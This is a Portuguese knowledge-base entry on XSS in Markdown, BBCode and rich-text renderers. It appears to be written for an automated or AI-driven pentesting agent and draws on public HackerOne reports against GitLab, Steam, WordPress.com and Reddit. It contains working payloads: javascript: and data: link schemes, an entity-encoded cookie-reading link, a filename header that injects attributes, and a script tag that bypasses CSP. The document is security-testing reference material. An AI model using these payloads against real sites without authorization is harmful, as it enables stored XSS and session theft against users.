---
title: XSS — Renderizadores de texto (Markdown, BBCode, rich-text)
tags: [xss, markdown, bbcode, rich-text, link, javascript-scheme, reference-filter, stored]
upstream: hexbrainai.com (HackerOne #526325 GitLab, #409850 Valve, #733248 Automattic, #1930763 Reddit, #299728 HackerOne, #1212067 GitLab, #1731349 GitLab)
---

# XSS — renderizadores de texto (Markdown, BBCode, rich-text)

> Um renderizador transforma **texto do usuário em HTML**. Ele costuma escapar
> `<`/`>` (então `<script>` não passa), mas **não valida o esquema das URLs que
> gera**. O link vira `href`/`src` e um `javascript:` executa.

## Quando usar

- A aplicação aceita Markdown, BBCode, wiki, editor rich-text, "descrição",
  comentário, título, nome de projeto, mensagem de chat.
- O conteúdo é renderizado como HTML em outra tela (stored) ou na mesma (refletido).
- `<script>` está bloqueado, mas links/imagens são gerados a partir do texto.

## 1. Por que é um sink diferente

O input **não** é refletido cru: ele é *parseado* e *re-renderizado*. Então o
mapa de encoding de `xss-deteccao-e-contexto` não se aplica direto — o que importa
é o que o parser gera. Concentre-se no HTML **de saída** (link, imagem, referência),
não no texto de entrada.

## 2. Bypass de esquema em link Markdown

O renderizador converte `[texto](url)` em `<a href="url">`. Se ele só remove
`http(s)://` e confia no resto, injete um esquema perigoso:

```
[x](javascript:alert(93471))
[x](data:text/html,<script>alert(93471)</script>)
[x](vbscript:msgbox(93471))
```

### 2.1. Link hierárquico (GitLab Wiki: `.` → `javascript:`)

No GitLab, um link **relativo** começando com `.` é tratado como "hierarchical
link" e o `.` é convertido em `javascript:`:

```
Título/Slug: javascript:
Conteúdo:    [XSS](.alert(93471);)
```

Renderiza `<a href="javascript:alert(93471);">XSS</a>`. `[..](alert(1))` também
vira `javascript:alert(1)`.

O **título** também pode enganar o parser: `JavaScript::SubClassName.function_name`
faz o app reconhecer o esquema e descartar o resto, gerando `JavaScript:`.

## 3. Entidade no esquema (`&colon;`)

Quando o filtro bloqueia `javascript:` literal mas o navegador **decodifica
entidades** no atributo, troque os dois-pontos:

```html
<iframe <><a href=javascript&colon;alert(document.cookie)>Click Here</a>=&gt;&lt;/iframe&gt;
```

O `<>` logo após `iframe` "engole" o fechamento original e o `<a>` é
interpretado (WordPress.com; funciona em comentário, corpo e título).

## 4. BBCode `[url]` → `javascript:` (apps React)

React escapa HTML com segurança, mas **não bloqueia `javascript:` em `href`**:

```
[url=javascript:alert(93471)]clique[/url]
```

Vira `<a href="javascript:alert(93471)">clique</a>` e executa no clique (Steam
chat; XSS persistente via WebSocket binário). Teste `javascript:` em **todos** os
campos de URL do BBCode (link, imagem, vídeo, menção, emoji).

## 5. Reference filters e `data-original` (GitLab)

Renderizadores que substituem "referências" (link para design/imagem) montam o
`href` por **concatenação de string**:

```ruby
link = %(<a href="#{url}" title="#{escape_once(title)}" ...>#{content}</a>)
```

Se o `url` contém `"`, ele quebra o atributo. O `url` vem do **nome do arquivo**.
Para pular o sanitizador de upload (workhorse/CarrierWave), envie o multipart
com `filename*` (RFC 5987):

```
Content-Disposition: form-data; name="1"; filename*=ASCII-8BIT''bbb%22class%3D%22gfm%22a%3D%27.png
```

O nome resultante `bbb"class="gfm"a='.png` injeta atributos no `<a>`. Encadeie com
o `ReferenceRedactor`, que reconstrói o nó a partir de `data-original`:

```html
<a href='.../designs/bbb%22...png'>
' data-design="1" data-issue="1" data-reference-type="design"
data-original="&lt;script src='https://apis.google.com/complete/search?client=chrome&q=alert(93471);//&callback=setTimeout'&gt;&lt;/script&gt;"
</a>
```

O `data-original` é interpretado como HTML → stored XSS. O bypass de CSP usa
JSONP (ver `xss-csp-bypass` e `xss-csp-gadgets`).

## 6. Injeção de atributos via `lang` de diagramas

Se o alvo habilita Kroki, `pre > code` com `lang` válido vira `<img>`, e o código
usa `node.parent['lang'] || node['lang']` — o `lang` do `<pre>` (arbitrário) vence:

```html
<a><pre lang='f/" onerror=alert(1) onload=alert(1) '><code lang="wavedrom">xss</code></pre></a>
```

Gera `<img src=".../f/" onerror=alert(1) ... />`. Se `class` não puder ser setado,
use `data-*` como gadget de CSP (ver `xss-csp-gadgets`).

## 7. Parser quebrado por caracteres de confusão

Parsers de Markdown têm bugs de escape. No HackerOne, `_` + `@` geravam uma tag
inválida que aceitava atributos:

```
</http:<marquee>hello
```

virou `<a title="/http:<marquee" href="/http:%3Cmarquee">/http:<marquee>hello</a>`.
Teste sequências: `_@`, `_<`, `][`, `](`, `<>`, `<a><pre>`, `</http:`.

## Onde procurar

- Campos de descrição/comentário/wiki/título de issue/MR/README.
- Nome de arquivo/design/anexo referenciado no texto.
- BBCode de chat/mensagem.
- Blocos de diagrama/código com `lang`.

## Evidência mínima (`record_finding`)

- `evidence`: o **HTML renderizado** (link/imagem/referência) com o esquema
  perigoso, não só o texto enviado.
- `control_evidence`: o mesmo texto com um link `https://` legítimo, mostrando o
  template original.
- `impact`: se o esquema exige clique (`<a href=javascript:>`), declare isso.

## Cobertura (`record_coverage`)

- `renderizador` — qual sintaxe (Markdown/BBCode/rich-text/referência)?
- `link-scheme` — `javascript:`/`data:` aceitos no link gerado?
- `referencia-upload` — nome de arquivo vira `href`/`src`/`title`?
- `data-original` — algum `data-*` é interpretado como HTML?

## Falsos positivos e kill signals

- `javascript:` no texto **não renderizado** (exibido como texto puro) → sem XSS.
- Link gerado mas o app força `rel=noopener`/`target=_blank` e não há clique
  possível (elemento oculto) → impacto baixo.
- Sanitizador remove o esquema após decode (`javascript:` some no HTML final).
- `data-original` escapado (`&lt;script&gt;`) e não reinterpretado.

## Orçamento e parada

- Teste o esquema em **um** link primeiro; se o renderizador neutraliza, não
  repita em todos os campos.
- Se o `<` não chega ao HTML e não há link/imagem gerado, o vetor é outro
  (`xss-atributos-e-urls`, `xss-bypass-encoding-js`).
